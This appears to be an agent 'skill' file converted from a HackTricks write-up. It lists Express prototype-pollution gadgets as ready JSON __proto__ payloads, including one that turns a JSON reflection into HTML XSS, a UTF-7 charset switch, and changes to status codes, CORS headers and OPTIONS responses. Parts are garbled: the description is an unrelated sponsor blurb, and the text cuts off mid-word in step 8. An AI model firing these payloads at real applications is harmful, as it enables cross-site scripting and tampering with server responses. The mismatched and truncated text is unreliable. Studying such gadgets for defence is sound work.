---
id: challenge-express-prototype-pollution-gadgets-c65627
name: Express Prototype Pollution Gadgets
description: WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}
category: web
triggers: [express prototype pollution gadgets, xss, unknown, express, prototype, pollution, gadgets]
tools: []
artifacts: [.json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-caacb977b36a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Express Prototype Pollution Gadgets

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-caacb977b36a.json` (`TECH-8EBA90A8624C48DD`)
**Source validation:** `imported`

## When to use

- Express Prototype Pollution Gadgets
- xss
- Unknown

## Steps

### 1. Change JSON content-type to HTML

In an Express app using a JSON content type response and reflecting a JSON: In these cases XSS isn't normally possible with a JSON content type. However, with prototype pollution we can confuse Express to serve up an HTML response. This vulnerability relies on the application using res.send(obj) and using the body parser with the application/json content type. By polluting body and _body properties, it's possible to cause Express to serve up the HTML content type and reflect the _body property,

```bash
app.use(bodyParser.json({type: 'application/json'}));
app.post('/', function(req, res){
    _.merge({}, req.body);
   res.send(req.body);
});
```

**Expected:** {"__proto__":{"_body":true,"body":"evil()"}}

### 2. Render UTF7

It's possible to make express render UTF-7 content with:

**Expected:** {"__proto__":{"content-type": "application/json; charset=utf-7"}}

### 3. JSON spaces

The following PP will make attributes inside a JSON to have an extra space which won't break the functionality: Then a reflected JSON will looks like:

**Expected:** {"__proto__":{"json spaces": " "}} ... {"foo": "bar"} -- Note the extra space

### 4. Exposed Headers

The following PP gadget will make the server send back the HTTP header: Access-Control-Expose_headers: foo It requires the CORS module to be installed

**Expected:** {"__proto__":{"exposedHeaders":["foo"]}}

### 5. **OPTIONS Method**

With the following payload, it's possible to hide a method from an OPTIONS response:

**Expected:** // Original reponse: POST,GET,HEAD // Payload: {"__proto__":{"head":true}} //New response: POST;GET

### 6. **Status**

It's possible to change the returned status code using the following PP payload:

**Expected:** {"__proto__":{"status":510}}

### 7. Error

When you assign to a prototype with a primitive such as a string, it produces a no-op operation since the prototype has to be an object. If you attempt to assign a prototype object to the Object.prototype itself, this will throw an exception. We can use these two behaviours to detect if prototype pollution was successful:

```bash
({}).__proto__.__proto__={}//throws type exception
({}).__proto__.__proto__="x"//no-op does not throw exception
```

### 8. Reflected Value

When an application includes an object in its response, creating an attribute with an unusual name alongside proto can be insightful. Specifically, if only the unusual attribute is returned in the response, this could indicate the application's vulnerability: Moreover, in scenarios where a library like Lodash is employed, setting a property both via prototype pollution (PP) and directly inside the object offers another diagnostic approach. If such a property is omitted from the response, it sugg

**Expected:** {"unusualName":"value","__proto__":"test"} ... {"__proto__":{"a":"value1"},"a":"value2","b":"value3"} // If 'b' is the only property reflected, this indicates prototype pollution in Lodash

### 9. Allow Dots

There is an option in Express that allows you to create objects from query string parameters.\ You could definitely use it in a bug chain to exploit a prototype pollution vulnerability. ?foo.bar=baz create an object in Node.

**Expected:** {"__proto__":{"allowDots":true}}

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
